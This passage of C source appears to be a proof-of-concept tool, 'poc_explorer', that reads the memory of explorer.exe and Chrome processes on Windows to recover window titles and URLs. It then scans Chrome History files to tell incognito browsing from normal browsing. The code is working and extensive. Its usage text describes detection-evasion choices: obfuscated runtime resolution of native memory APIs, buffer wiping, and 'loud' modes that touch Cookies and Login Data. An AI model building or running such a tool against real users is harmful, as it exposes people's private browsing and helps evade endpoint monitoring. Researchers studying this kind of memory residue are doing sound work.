            selected = mbi.State == MEM_COMMIT && mbi.Type == MEM_PRIVATE &&
                       (p & 0xFF) == PAGE_READWRITE &&
                       (p & (PAGE_GUARD | PAGE_NOACCESS)) == 0;
        }
        if (selected)
            scan_region(h, base, size, p, mbi.Type, buf, want_titles, want_urls, &rep->titles,
                        &rep->urls, rep);
        uint64_t next = base + (uint64_t)size;
        if (next <= addr)
            break;
        addr = next;
    }

    CloseHandle(h);
    /* Wipe the scan buffer so recovered strings do not linger in our heap pages. */
    RtlSecureZeroMemory(buf, CHUNK + OVERLAP);
    free(buf);
    if (rep->titles.count > 1)
    {
        qsort(rep->titles.items, rep->titles.count, sizeof(TitleEntry), title_cmp);
    }
    {
        size_t w = 0;
        for (size_t i = 0; i < rep->urls.count; i++)
        {
            UrlEntry *u = &rep->urls.items[i];
            if (u->utf16le + u->ascii < URL_MIN_COPIES)
            {
                free(u->url);
                continue;
            }
            if (w != i)
                rep->urls.items[w] = rep->urls.items[i];
            w++;
        }
        rep->urls.count = w;
    }
    if (rep->urls.count > 1)
    {
        qsort(rep->urls.items, rep->urls.count, sizeof(UrlEntry), url_cmp);
    }
    rep->elapsed_ms = (double)(GetTickCount64() - t0);
    return 1;
}

static int list_processes(ProcList *out)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe))
    {
        do
        {
            if (out->count == out->cap)
            {
                size_t ncap = out->cap ? out->cap * 2 : 256;
                ProcInfo *ni = (ProcInfo *)realloc(out->items, ncap * sizeof(ProcInfo));
                if (!ni)
                    break;
                out->items = ni;
                out->cap = ncap;
            }
            ProcInfo *pi = &out->items[out->count++];
            pi->pid = pe.th32ProcessID;
            pi->ppid = pe.th32ParentProcessID;
            size_t k = 0;
            for (; k < 259 && pe.szExeFile[k]; k++)
                pi->name[k] = pe.szExeFile[k];
            pi->name[k] = 0;
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return 1;
}

typedef struct
{
    char *title; /* owned copy of the memory title */
    char *a;
    size_t alen; /* UTF-8 core needle */
    wchar_t *w;
    size_t wlen; /* UTF-16 core needle (code units) */
    int matched;
} DiskNeedle;

typedef struct
{
    DiskNeedle *needles;
    size_t nneedles;
    char profile[1024]; /* UTF-8 root path */
    unsigned files;
    uint64_t bytes;
    int available;
} DiskInfo;

static int join_path_w(wchar_t *out, size_t cap, const wchar_t *dir, const wchar_t *name)
{
    size_t dl = wcslen(dir), nl = wcslen(name);
    if (dl + 1 + nl + 1 > cap || (dl > 0 && dir[dl - 1] == L'\\'))
    {
        if (dl > 0 && dir[dl - 1] == L'\\')
        {
            if (dl + nl + 1 > cap)
                return 0;
            memcpy(out, dir, dl * sizeof(wchar_t));
            memcpy(out + dl, name, (nl + 1) * sizeof(wchar_t));
            return 1;
        }
        return 0;
    }
    memcpy(out, dir, dl * sizeof(wchar_t));
    out[dl] = L'\\';
    memcpy(out + dl + 1, name, (nl + 1) * sizeof(wchar_t));
    return 1;
}

static int path_is_file_w(const wchar_t *p)
{
    DWORD a = GetFileAttributesW(p);
    return a != INVALID_FILE_ATTRIBUTES && !(a & FILE_ATTRIBUTE_DIRECTORY);
}

static int default_user_data_dir(wchar_t *out, size_t cap)
{
    wchar_t base[2048];
    DWORD n = GetEnvironmentVariableW(L"LOCALAPPDATA", base, 2048);
    if (n == 0 || n >= 2048)
        return 0;
    size_t bl = wcslen(base);
    const wchar_t *suffix = L"Google\\Chrome\\User Data";
    size_t sl = wcslen(suffix);
    if (bl + 1 + sl + 1 > cap)
        return 0;
    memcpy(out, base, bl * sizeof(wchar_t));
    out[bl] = L'\\';
    memcpy(out + bl + 1, suffix, (sl + 1) * sizeof(wchar_t));
    return 1;
}

static void build_needle(const char *title, DiskNeedle *n)
{
    memset(n, 0, sizeof(*n));
    int wcount = MultiByteToWideChar(CP_UTF8, 0, title, -1, NULL, 0);
    if (wcount <= 0)
        return;
    wchar_t *w = (wchar_t *)malloc((size_t)wcount * sizeof(wchar_t));
    if (!w)
        return;
    MultiByteToWideChar(CP_UTF8, 0, title, -1, w, wcount);
    wcount--; /* exclude NUL */

    int s = 0;
    while (s < wcount && !is_content_w(w[s]))
        s++;
    int take = wcount - s;
    if (take > (int)MAX_TITLE_CORE_CHARS)
        take = (int)MAX_TITLE_CORE_CHARS;
    if (take < (int)MIN_TITLE_CORE)
    {
        free(w);
        return;
    }
    wchar_t *core = w + s;

    n->w = (wchar_t *)malloc((size_t)take * sizeof(wchar_t));
    if (n->w)
    {
        memcpy(n->w, core, (size_t)take * sizeof(wchar_t));
        n->wlen = (size_t)take;
    }
    int nb = WideCharToMultiByte(CP_UTF8, 0, core, take, NULL, 0, NULL, NULL);
    if (nb > 0)
    {
        n->a = (char *)malloc((size_t)nb);
        if (n->a)
        {
            WideCharToMultiByte(CP_UTF8, 0, core, take, n->a, nb, NULL, NULL);
            n->alen = (size_t)nb;
        }
    }
    free(w);
}

static int append_needle(DiskInfo *di, const char *key, char *a, size_t alen, wchar_t *w,
                         size_t wlen)
{
    for (size_t k = 0; k < di->nneedles; k++)
    {
        if (strcmp(di->needles[k].title, key) == 0)
        {
            free(a);
            free(w);
            return 1;
        }
    }
    DiskNeedle nd;
    memset(&nd, 0, sizeof(nd));
    nd.title = dup_str(key);
    if (!nd.title)
    {
        free(a);
        free(w);
        return 0;
    }
    nd.a = a;
    nd.alen = alen;
    nd.w = w;
    nd.wlen = wlen;
    DiskNeedle *nn = (DiskNeedle *)realloc(di->needles, (di->nneedles + 1) * sizeof(DiskNeedle));
    if (!nn)
    {
        free(nd.title);
        free(a);
        free(w);
        return 0;
    }
    di->needles = nn;
    di->needles[di->nneedles++] = nd;
    return 1;
}

static int url_core_needle(const char *url, char *out, size_t outcap)
{
    const char *scheme = strstr(url, "://");
    if (!scheme)
        return 0;
    const char *rest = scheme + 3;
    size_t host_port_len = strcspn(rest, "/?#");
    if (host_port_len >= 512)
        return 0;
    char host_port[512];
    memcpy(host_port, rest, host_port_len);
    host_port[host_port_len] = 0;
    const char *at = strrchr(host_port, '@');
    const char *hp = at ? at + 1 : host_port;
    size_t hl = 0;
    while (hp[hl] && hp[hl] != ':')
        hl++;
    if (hl == 0 || hl >= 512)
        return 0;
    char host[512];
    for (size_t i = 0; i < hl; i++)
    {
        char c = hp[i];
        host[i] = (c >= 'A' && c <= 'Z') ? (char)(c + 32) : c;
    }
    host[hl] = 0;
    const char *h = host;
    if (starts_with(h, "www."))
        h += 4;

    const char *after_host = rest + host_port_len;
    size_t nf_len = strcspn(after_host, "#");
    size_t path_len = 0;
    while (path_len < nf_len && after_host[path_len] != '?')
        path_len++;
    const char *query = (path_len < nf_len) ? after_host + path_len + 1 : "";
    size_t query_len = (path_len < nf_len) ? nf_len - path_len - 1 : 0;
    if (path_len > URL_MAX_CHARS)
        return 0;
    char path[URL_MAX_CHARS + 1];
    memcpy(path, after_host, path_len);
    path[path_len] = 0;

    char qval[URL_MAX_CHARS + 1];
    qval[0] = 0;
    size_t qi = 0;
    while (qi < query_len)
    {
        size_t seg = qi;
        while (qi < query_len && query[qi] != '&')
            qi++;
        size_t seglen = qi - seg;
        if (seglen > 2 && memcmp(query + seg, "q=", 2) == 0)
        {
            size_t vl = seglen - 2;
            if (vl >= sizeof(qval))
                vl = sizeof(qval) - 1;
            memcpy(qval, query + seg + 2, vl);
            qval[vl] = 0;
            break;
        }
        if (qi < query_len)
            qi++;
    }

    char needle[512 + URL_MAX_CHARS + 32];
    if (qval[0] &&
        (strcmp(path, "/") == 0 || strcmp(path, "/search") == 0 || ends_with(path, "/search")))
    {
        snprintf(needle, sizeof(needle), "%s%s?q=%s", h, path, qval);
    }
    else if (strcmp(path, "/") == 0 && query_len > 0)
    {
        size_t fl = 0;
        while (fl < query_len && query[fl] != '&')
            fl++;
        char first[URL_MAX_CHARS + 1];
        if (fl >= sizeof(first))
            fl = sizeof(first) - 1;
        memcpy(first, query, fl);
        first[fl] = 0;
        snprintf(needle, sizeof(needle), "%s/?%s", h, first);
    }
    else
    {
        snprintf(needle, sizeof(needle), "%s%s", h, path);
    }
    if (strlen(needle) < MIN_TITLE_CORE || strlen(needle) + 1 > outcap)
        return 0;
    strcpy(out, needle);
    return 1;
}

static void add_needles_from_reports(DiskInfo *di, const ProcReport *reports, size_t nreports)
{
    for (size_t r = 0; r < nreports; r++)
    {
        for (size_t t = 0; t < reports[r].titles.count; t++)
        {
            const char *title = reports[r].titles.items[t].title;
            int seen = 0;
            for (size_t k = 0; k < di->nneedles; k++)
            {
                if (strcmp(di->needles[k].title, title) == 0)
                {
                    seen = 1;
                    break;
                }
            }
            if (seen)
                continue;
            DiskNeedle nd;
            build_needle(title, &nd);
            if (!nd.a && !nd.w)
                continue; /* too short: stays incognito candidate */
            append_needle(di, title, nd.a, nd.alen, nd.w, nd.wlen);
        }
        for (size_t u = 0; u < reports[r].urls.count; u++)
        {
            const char *url = reports[r].urls.items[u].url;
            int seen = 0;
            for (size_t k = 0; k < di->nneedles; k++)
            {
                if (strcmp(di->needles[k].title, url) == 0)
                {
                    seen = 1;
                    break;
                }
            }
            if (seen)
                continue;
            char core[512 + URL_MAX_CHARS + 32];
            if (!url_core_needle(url, core, sizeof(core)))
                continue;
            char *a = dup_str(core);
            wchar_t *w = utf8_to_wide_dup(core);
            if (!a || !w)
            {
                free(a);
                free(w);
                continue;
            }
            append_needle(di, url, a, strlen(core), w, wcslen(w));
        }
    }
}

static int needle_matched(const DiskInfo *di, const char *title)
{
    for (size_t i = 0; i < di->nneedles; i++)
    {
        if (strcmp(di->needles[i].title, title) == 0)
            return di->needles[i].matched;
    }
    return 0;
}

static void scan_disk_file(const wchar_t *path, DiskInfo *di, int *done)
{
    HANDLE h = CreateFileW(path, GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE)
        return;
    LARGE_INTEGER li;
    if (!GetFileSizeEx(h, &li) || li.QuadPart <= 0 || li.QuadPart > (LONGLONG)MAX_DISK_FILE)
    {
        CloseHandle(h);
        return;
    }
    size_t size = (size_t)li.QuadPart;
    unsigned char *data = (unsigned char *)malloc(size);
    if (!data)
    {
        CloseHandle(h);
        return;
    }
    size_t got = 0;

    while (got < size)
    {
        DWORD n = 0;
        DWORD want = (size - got > 0x40000000u) ? 0x40000000u : (DWORD)(size - got);
        if (!ReadFile(h, data + got, want, &n, NULL) || n == 0)
            break;
        got += n;
    }

    CloseHandle(h);

    if (got != size)
    {
        free(data);
        return;
    }
    di->files++;
    di->bytes += (uint64_t)size;
    for (size_t i = 0; i < di->nneedles; i++)
    {
        DiskNeedle *nd = &di->needles[i];
        if (nd->matched)
            continue;
        int hit = 0;
        if (nd->a && mem_find(data, size, (const unsigned char *)nd->a, nd->alen))
            hit = 1;
        if (!hit && nd->w &&
            mem_find(data, size, (const unsigned char *)nd->w, nd->wlen * sizeof(wchar_t)))
            hit = 1;
        if (hit)
            nd->matched = 1;
    }
    free(data);
    if (di->nneedles > 0)
    {
        size_t m = 0;
        for (size_t i = 0; i < di->nneedles; i++)
            m += di->needles[i].matched ? 1u : 0u;
        if (m == di->nneedles)
            *done = 1;
    }
}

static void walk_profile_dir(const wchar_t *dir, DiskInfo *di, int *done)
{
    if (*done)
        return;
    wchar_t pattern[4096];
    if (!join_path_w(pattern, 4096, dir, L"*"))
        return;
    WIN32_FIND_DATAW fd;
    HANDLE h = FindFirstFileW(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE)
        return;
    do
    {
        if (wcscmp(fd.cFileName, L".") == 0 || wcscmp(fd.cFileName, L"..") == 0)
            continue;
        wchar_t full[4096];
        if (!join_path_w(full, 4096, dir, fd.cFileName))
            continue;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
        {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)
                continue;
            walk_profile_dir(full, di, done);
        }
        else
        {
            scan_disk_file(full, di, done);
        }
        if (*done)
            break;
    } while (FindNextFileW(h, &fd));
    FindClose(h);
}

static int add_dir_w(wchar_t ***dirs, size_t *count, size_t *cap, const wchar_t *p)
{
    if (*count == *cap)
    {
        size_t ncap = *cap ? *cap * 2 : 8;
        wchar_t **nd = (wchar_t **)realloc(*dirs, ncap * sizeof(wchar_t *));
        if (!nd)
            return 0;
        *dirs = nd;
        *cap = ncap;
    }
    wchar_t *dup = (wchar_t *)malloc((wcslen(p) + 1) * sizeof(wchar_t));
    if (!dup)
        return 0;
    wcscpy(dup, p);
    (*dirs)[(*count)++] = dup;
    return 1;
}

/* Returns 1 if a usable disk index exists (di->available = 1). */
static int build_disk_info(const wchar_t *root, int all_files, DiskInfo *di,
                           char *status, size_t scap)
{
    /* NOTE: do not memset di here; the caller already filled di->needles. */
    di->available = 0;
    di->files = 0;
    di->bytes = 0;
    DWORD attr = GetFileAttributesW(root);
    if (attr == INVALID_FILE_ATTRIBUTES || !(attr & FILE_ATTRIBUTE_DIRECTORY))
    {
        snprintf(status, scap, "profile path not found");
        return 0;
    }
    wchar_t **dirs = NULL;
    size_t ndirs = 0, dcap = 0;
    wchar_t hist[4096];
    if (join_path_w(hist, 4096, root, L"History") && path_is_file_w(hist))
    {
        add_dir_w(&dirs, &ndirs, &dcap, root);
    }
    wchar_t pattern[4096];
    if (join_path_w(pattern, 4096, root, L"*"))
    {
        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW(pattern, &fd);
        if (h != INVALID_HANDLE_VALUE)
        {
            do
            {
                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY))
                    continue;
                if (wcscmp(fd.cFileName, L".") == 0 || wcscmp(fd.cFileName, L"..") == 0)
                    continue;
                wchar_t child[4096];
                if (!join_path_w(child, 4096, root, fd.cFileName))
                    continue;
                if (join_path_w(hist, 4096, child, L"History") && path_is_file_w(hist))
                {
                    add_dir_w(&dirs, &ndirs, &dcap, child);
                }
            } while (FindNextFileW(h, &fd));
            FindClose(h);
        }
    }
    if (ndirs == 0)
    {
        for (size_t i = 0; i < ndirs; i++)
            free(dirs[i]);
        free(dirs);
        snprintf(status, scap, "no Chrome profile (History database) under profile path");
        return 0;
    }

    wide_to_utf8(root, di->profile, (int)sizeof(di->profile));
    di->available = 1;

    /* Nothing to match and/or nothing to look for: do not touch profile files. */
    if (di->nneedles > 0)
    {
        int done = 0;
        for (size_t i = 0; i < ndirs && !done; i++)
        {
            if (all_files)
            {
                walk_profile_dir(dirs[i], di, &done);
            }
            else
            {
                static const wchar_t *const names[3] = {L"History", L"History-journal",
                                                        L"History-wal"};
                for (int k = 0; k < 3 && !done; k++)
                {
                    wchar_t p[4096];
                    if (join_path_w(p, 4096, dirs[i], names[k]) && path_is_file_w(p))
                    {
                        scan_disk_file(p, di, &done);
                    }
                }
            }
        }
    }
    for (size_t i = 0; i < ndirs; i++)
        free(dirs[i]);
    free(dirs);
    return 1;
}

static void region_label(DWORD protect, DWORD type, char *out, size_t cap)
{
    char tbuf[24], pbuf[24];
    const char *t = tbuf;
    const char *p = pbuf;
    switch (type)
    {
    case MEM_PRIVATE:
        t = "PRIVATE";
        break;
    case MEM_MAPPED:
        t = "MAPPED";
        break;
    case MEM_IMAGE:
        t = "IMAGE";
        break;
    default:
        snprintf(tbuf, sizeof(tbuf), "0x%lX", (unsigned long)type);
        break;
    }
    switch (protect)
    {
    case PAGE_READONLY:
        p = "R";
        break;
    case PAGE_READWRITE:
        p = "RW";
        break;
    case PAGE_WRITECOPY:
        p = "WC";
        break;
    case PAGE_EXECUTE_READ:
        p = "XR";
        break;
    case PAGE_EXECUTE_READWRITE:
        p = "XRW";
        break;
    case PAGE_EXECUTE_WRITECOPY:
        p = "XWC";
        break;
    default:
        snprintf(pbuf, sizeof(pbuf), "0x%lX", (unsigned long)protect);
        break;
    }
    snprintf(out, cap, "%s %s", t, p);
}

#define MAX_TEXT_DISPLAY 100u

#define BOX_H "\xE2\x94\x80"
#define BOX_V "\xE2\x94\x82"
#define BOX_TL "\xE2\x94\x8C"
#define BOX_TR "\xE2\x94\x90"
#define BOX_BL "\xE2\x94\x94"
#define BOX_BR "\xE2\x94\x98"
#define BOX_TD "\xE2\x94\xAC"
#define BOX_TU "\xE2\x94\xB4"
#define BOX_ML "\xE2\x94\x9C"
#define BOX_MR "\xE2\x94\xA4"
#define BOX_MM "\xE2\x94\xBC"

static size_t display_len(size_t len)
{
    return len <= MAX_TEXT_DISPLAY ? len : MAX_TEXT_DISPLAY;
}

static size_t num_digits_u64(uint64_t v)
{
    size_t n = 1;
    while (v >= 10)
    {
        v /= 10;
        n++;
    }
    return n;
}

static void print_cell_left(const char *s, size_t width)
{
    size_t len = strlen(s);
    fputs(s, stdout);
    for (size_t i = len; i < width; i++)
        putchar(' ');
}

static void print_cell_right(const char *s, size_t width)
{
    size_t len = strlen(s);
    for (size_t i = len; i < width; i++)
        putchar(' ');
    fputs(s, stdout);
}

static void print_cell_text(const char *s, size_t width)
{
    size_t len = strlen(s);
    size_t show = len <= MAX_TEXT_DISPLAY ? len : MAX_TEXT_DISPLAY - 2;
    fwrite(s, 1, show, stdout);
    if (len > MAX_TEXT_DISPLAY)
        fputs("..", stdout);
    size_t dw = display_len(len);
    for (size_t i = dw; i < width; i++)
        putchar(' ');
}

static void print_box_border(const size_t *w, const char *left, const char *mid, const char *right)
{
    fputs(left, stdout);
    for (int i = 0; i < 7; i++)
    {
        if (i > 0)
            fputs(mid, stdout);
        for (size_t k = 0; k < w[i] + 2; k++)
            fputs(BOX_H, stdout);
    }
    fputs(right, stdout);
    putchar('\n');
}

static void print_box_row(const char *cls, const char *copies, const char *utf16le,
                          const char *ascii, const char *addr, const char *region,
                          const char *text, const size_t *w)
{
    fputs(BOX_V, stdout);
    putchar(' ');
    print_cell_left(cls, w[0]);
    fputs(" " BOX_V " ", stdout);
    print_cell_right(copies, w[1]);
    fputs(" " BOX_V " ", stdout);
    print_cell_right(utf16le, w[2]);
    fputs(" " BOX_V " ", stdout);
    print_cell_right(ascii, w[3]);
    fputs(" " BOX_V " ", stdout);
    print_cell_left(addr, w[4]);
    fputs(" " BOX_V " ", stdout);
    print_cell_left(region, w[5]);
    fputs(" " BOX_V " ", stdout);
    print_cell_text(text, w[6]);
    fputs(" " BOX_V "\n", stdout);
}

static void print_reports(const ProcReport *reports, size_t n)
{
    static const char *const headers[7] = {"class", "copies", "utf16le", "ascii",
                                           "addr", "region", "text"};
    size_t w[7];
    for (int i = 0; i < 7; i++)
        w[i] = strlen(headers[i]);
    size_t rows = 0;

    for (size_t r = 0; r < n; r++)
    {
        const ProcReport *rep = &reports[r];
        if (!rep->ok)
        {
            fprintf(stderr, "%s (pid %lu): %s\n", rep->process, (unsigned long)rep->pid,
                    rep->error);
            continue;
        }
        rows += rep->titles.count + rep->urls.count;
        for (size_t i = 0; i < rep->titles.count; i++)
        {
            const TitleEntry *t = &rep->titles.items[i];
            char lab[64], abuf[32];
            region_label(t->first_protect, t->first_type, lab, sizeof(lab));
            snprintf(abuf, sizeof(abuf), "0x%llX", (unsigned long long)t->first_addr);
            size_t c0 = strlen(class_label(t->cls));
            size_t c1 = num_digits_u64((uint64_t)t->utf16le + t->ascii);
            size_t c2 = num_digits_u64(t->utf16le);
            size_t c3 = num_digits_u64(t->ascii);
            size_t c4 = strlen(abuf);
            size_t c5 = strlen(lab);
            size_t c6 = display_len(strlen(t->title));
            if (c0 > w[0])
                w[0] = c0;
            if (c1 > w[1])
                w[1] = c1;
            if (c2 > w[2])
                w[2] = c2;
            if (c3 > w[3])
                w[3] = c3;
            if (c4 > w[4])
                w[4] = c4;
            if (c5 > w[5])
                w[5] = c5;
            if (c6 > w[6])
                w[6] = c6;
        }
        for (size_t i = 0; i < rep->urls.count; i++)
        {
            const UrlEntry *u = &rep->urls.items[i];
            char lab[64], abuf[32];
            region_label(u->first_protect, u->first_type, lab, sizeof(lab));
            snprintf(abuf, sizeof(abuf), "0x%llX", (unsigned long long)u->first_addr);
            size_t c0 = strlen(class_label(u->cls));
            size_t c1 = num_digits_u64((uint64_t)u->utf16le + u->ascii);
            size_t c2 = num_digits_u64(u->utf16le);
            size_t c3 = num_digits_u64(u->ascii);
            size_t c4 = strlen(abuf);
            size_t c5 = strlen(lab);
            size_t c6 = display_len(strlen(u->url));
            if (c0 > w[0])
                w[0] = c0;
            if (c1 > w[1])
                w[1] = c1;
            if (c2 > w[2])
                w[2] = c2;
            if (c3 > w[3])
                w[3] = c3;
            if (c4 > w[4])
                w[4] = c4;
            if (c5 > w[5])
                w[5] = c5;
            if (c6 > w[6])
                w[6] = c6;
        }
    }

    if (rows == 0)
        return;

    print_box_border(w, BOX_TL, BOX_TD, BOX_TR);
    print_box_row(headers[0], headers[1], headers[2], headers[3], headers[4], headers[5],
                  headers[6], w);
    print_box_border(w, BOX_ML, BOX_MM, BOX_MR);

    for (size_t r = 0; r < n; r++)
    {
        const ProcReport *rep = &reports[r];
        if (!rep->ok)
            continue;
        for (size_t i = 0; i < rep->titles.count; i++)
        {
            const TitleEntry *t = &rep->titles.items[i];
            char lab[64], abuf[32], n1[24], n2[24], n3[24];
            region_label(t->first_protect, t->first_type, lab, sizeof(lab));
            snprintf(abuf, sizeof(abuf), "0x%llX", (unsigned long long)t->first_addr);
            snprintf(n1, sizeof(n1), "%u", t->utf16le + t->ascii);
            snprintf(n2, sizeof(n2), "%u", t->utf16le);
            snprintf(n3, sizeof(n3), "%u", t->ascii);
            print_box_row(class_label(t->cls), n1, n2, n3, abuf, lab, t->title, w);
        }
        for (size_t i = 0; i < rep->urls.count; i++)
        {
            const UrlEntry *u = &rep->urls.items[i];
            char lab[64], abuf[32], n1[24], n2[24], n3[24];
            region_label(u->first_protect, u->first_type, lab, sizeof(lab));
            snprintf(abuf, sizeof(abuf), "0x%llX", (unsigned long long)u->first_addr);
            snprintf(n1, sizeof(n1), "%u", u->utf16le + u->ascii);
            snprintf(n2, sizeof(n2), "%u", u->utf16le);
            snprintf(n3, sizeof(n3), "%u", u->ascii);
            print_box_row(class_label(u->cls), n1, n2, n3, abuf, lab, u->url, w);
        }
    }
    print_box_border(w, BOX_BL, BOX_TU, BOX_BR);
}

static void json_string(const char *s)
{
    putchar('"');
    for (const unsigned char *p = (const unsigned char *)s; *p; p++)
    {
        unsigned char c = *p;
        switch (c)
        {
        case '"':
            fputs("\\\"", stdout);
            break;
        case '\\':
            fputs("\\\\", stdout);
            break;
        case '\n':
            fputs("\\n", stdout);
            break;
        case '\r':
            fputs("\\r", stdout);
            break;
        case '\t':
            fputs("\\t", stdout);
            break;
        default:
            if (c < 0x20)
                printf("\\u%04x", c);
            else
                putchar(c);
        }
    }
    putchar('"');
}

static void print_json_reports(const ProcReport *reports, size_t n)
{
    fputs("[\n", stdout);
    for (size_t r = 0; r < n; r++)
    {
        const ProcReport *rep = &reports[r];
        fputs("  {\n", stdout);
        fputs("    \"process\": ", stdout);
        json_string(rep->process);
        fputs(",\n", stdout);
        printf("    \"pid\": %lu,\n", (unsigned long)rep->pid);
        printf("    \"ok\": %s,\n", rep->ok ? "true" : "false");
        if (rep->ok)
        {
            fputs("    \"error\": null,\n", stdout);
        }
        else
        {
            fputs("    \"error\": ", stdout);
            json_string(rep->error);
            fputs(",\n", stdout);
        }
        printf("    \"bytes_read\": %llu,\n", (unsigned long long)rep->bytes_read);
        printf("    \"regions_read\": %u,\n", rep->regions_read);
        printf("    \"queries\": %llu,\n", (unsigned long long)rep->queries);
        printf("    \"reads\": %llu,\n", (unsigned long long)rep->reads);
        printf("    \"elapsed_ms\": %.0f,\n", rep->elapsed_ms);
        if (rep->profile[0])
        {
            fputs("    \"profile\": ", stdout);
            json_string(rep->profile);
            fputs(",\n", stdout);
        }
        else
        {
            fputs("    \"profile\": null,\n", stdout);
        }
        printf("    \"disk_files\": %u,\n", rep->disk_files);
        printf("    \"disk_bytes\": %llu,\n", (unsigned long long)rep->disk_bytes);
        fputs("    \"titles\": [", stdout);
        for (size_t i = 0; i < rep->titles.count; i++)
        {
            const TitleEntry *t = &rep->titles.items[i];
            char lab[64];
            region_label(t->first_protect, t->first_type, lab, sizeof(lab));
            if (i > 0)
                putchar(',');
            fputs("\n      {\"title\": ", stdout);
            json_string(t->title);
            printf(", \"class\": \"%s\", \"copies\": %u, \"utf16le\": %u, \"ascii\": %u, "
                   "\"first_address\": \"0x%llX\", \"first_region\": ",
                   class_label(t->cls), t->utf16le + t->ascii, t->utf16le, t->ascii,
                   (unsigned long long)t->first_addr);
            json_string(lab);
            putchar('}');
        }
        if (rep->titles.count > 0)
            fputs("\n    ", stdout);
        fputs("],\n    \"urls\": [", stdout);
        for (size_t i = 0; i < rep->urls.count; i++)
        {
            const UrlEntry *u = &rep->urls.items[i];
            char lab[64];
            region_label(u->first_protect, u->first_type, lab, sizeof(lab));
            if (i > 0)
                putchar(',');
            fputs("\n      {\"url\": ", stdout);
            json_string(u->url);
            printf(", \"class\": \"%s\", \"copies\": %u, \"utf16le\": %u, \"ascii\": %u, "
                   "\"first_address\": \"0x%llX\", \"first_region\": ",
                   class_label(u->cls), u->utf16le + u->ascii, u->utf16le, u->ascii,
                   (unsigned long long)u->first_addr);
            json_string(lab);
            putchar('}');
        }
        if (rep->urls.count > 0)
            fputs("\n    ", stdout);
        fputs("]\n  }", stdout);
        if (r + 1 < n)
            putchar(',');
        putchar('\n');
    }
    fputs("]\n", stdout);
}

static void usage(void)
{
    printf(
        "poc_explorer (C): Chrome window title residue in process memory\n"
        "\n"
        "USAGE:\n"
        "  poc_explorer.exe                  explorer.exe titles + running Chrome URLs\n"
        "  poc_explorer.exe --pid <pid>      scan one process\n"
        "  poc_explorer.exe --user-data-dir <path>  Chrome User Data root (or profile dir)\n"
        "  poc_explorer.exe --no-disk-check  skip incognito/normal classification\n"
        "  poc_explorer.exe --json           JSON output\n"
        "\n"
        "OPSEC defaults (quiet):\n"
        "  native ntdll memory calls resolved at runtime by obfuscated name\n"
        "  (kernel32 process and memory scan helper imports are not used)\n"
        "  scan: MEM_PRIVATE + PAGE_READWRITE regions only, 16 MB read chunks\n"
        "  disk check: History database files only (never Cookies/Login Data)\n"
        "  read buffer zeroed before release\n"
        "\n"
        "LOUD options:\n"
        "  --all-regions      also scan committed readable non image regions (MAPPED/R, ...)\n"
        "  --disk-all-files   classify against every file in the profile dirs\n"
        "                     (touches Cookies / Login Data / Web Data; EDR noisy)\n");
}

int main(int argc, char **argv)
{
    SetConsoleOutputCP(CP_UTF8);

    int json = 0, have_pid = 0, want_help = 0;
    int no_disk_check = 0, disk_all_files = 0, all_regions = 0;
    DWORD pid_arg = 0;
    const char *user_data_dir = NULL;
    for (int i = 1; i < argc; i++)
    {
        if (strcmp(argv[i], "--pid") == 0)
        {
            if (i + 1 >= argc)
            {
                fprintf(stderr, "error: --pid needs a value\n");
                return 2;
            }
            char *endp = NULL;
            unsigned long v = strtoul(argv[++i], &endp, 10);
            if (!endp || *endp || v == 0 || v > 0xFFFFFFFFul)
            {
                fprintf(stderr, "error: invalid pid: %s\n", argv[i]);
                return 2;
            }
            pid_arg = (DWORD)v;
            have_pid = 1;
        }
        else if (strcmp(argv[i], "--json") == 0)
        {
            json = 1;
        }
        else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0)
        {
            want_help = 1;
        }
        else if (strcmp(argv[i], "--no-disk-check") == 0)
        {
            no_disk_check = 1;
        }
        else if (strcmp(argv[i], "--disk-all-files") == 0)
        {
            disk_all_files = 1;
        }
        else if (strcmp(argv[i], "--all-regions") == 0)
        {
            all_regions = 1;
        }
        else if (strcmp(argv[i], "--user-data-dir") == 0)
        {
            if (i + 1 >= argc)
            {
                fprintf(stderr, "error: --user-data-dir needs a value\n");
                return 2;
            }
            user_data_dir = argv[++i];
        }
        else
        {
            fprintf(stderr, "error: unknown argument: %s\n\n", argv[i]);
            usage();
            return 2;
        }
    }
    if (want_help)
    {
        usage();
        return 0;
    }
    char nterr[256];
    if (!load_native_api(nterr, sizeof(nterr)))
    {
        fprintf(stderr, "error: %s\n", nterr);
        return 1;
    }

    ProcList procs;
    memset(&procs, 0, sizeof(procs));
    if (!list_processes(&procs))
    {
        fprintf(stderr, "error: CreateToolhelp32Snapshot failed (error %lu)\n",
                (unsigned long)GetLastError());
        return 1;
    }

    Target *targets = (Target *)calloc(procs.count ? procs.count : 1, sizeof(Target));
    if (!targets)
        return 1;
    size_t n_targets = 0;

    if (have_pid)
    {
        targets[n_targets].pid = pid_arg;
        targets[n_targets].want_titles = 1;
        const wchar_t *nm = L"unknown";
        for (size_t i = 0; i < procs.count; i++)
        {
            if (procs.items[i].pid == pid_arg)
            {
                nm = procs.items[i].name;
                break;
            }
        }
        targets[n_targets].want_urls = (_wcsicmp(nm, L"chrome.exe") == 0);
        wide_to_utf8(nm, targets[n_targets].name, (int)sizeof(targets[n_targets].name));
        n_targets++;
    }
    else
    {
        for (size_t i = 0; i < procs.count; i++)
        {
            if (_wcsicmp(procs.items[i].name, L"explorer.exe") == 0)
            {
                targets[n_targets].pid = procs.items[i].pid;
                targets[n_targets].want_titles = 1;
                targets[n_targets].want_urls = 0;
                wide_to_utf8(procs.items[i].name, targets[n_targets].name,
                             (int)sizeof(targets[n_targets].name));
                n_targets++;
            }
        }
        if (n_targets == 0)
        {
            fprintf(stderr, "error: no explorer.exe process found (use --pid <pid>)\n");
            free(targets);
            free(procs.items);
            return 1;
        }
        for (size_t i = 0; i < procs.count; i++)
        {
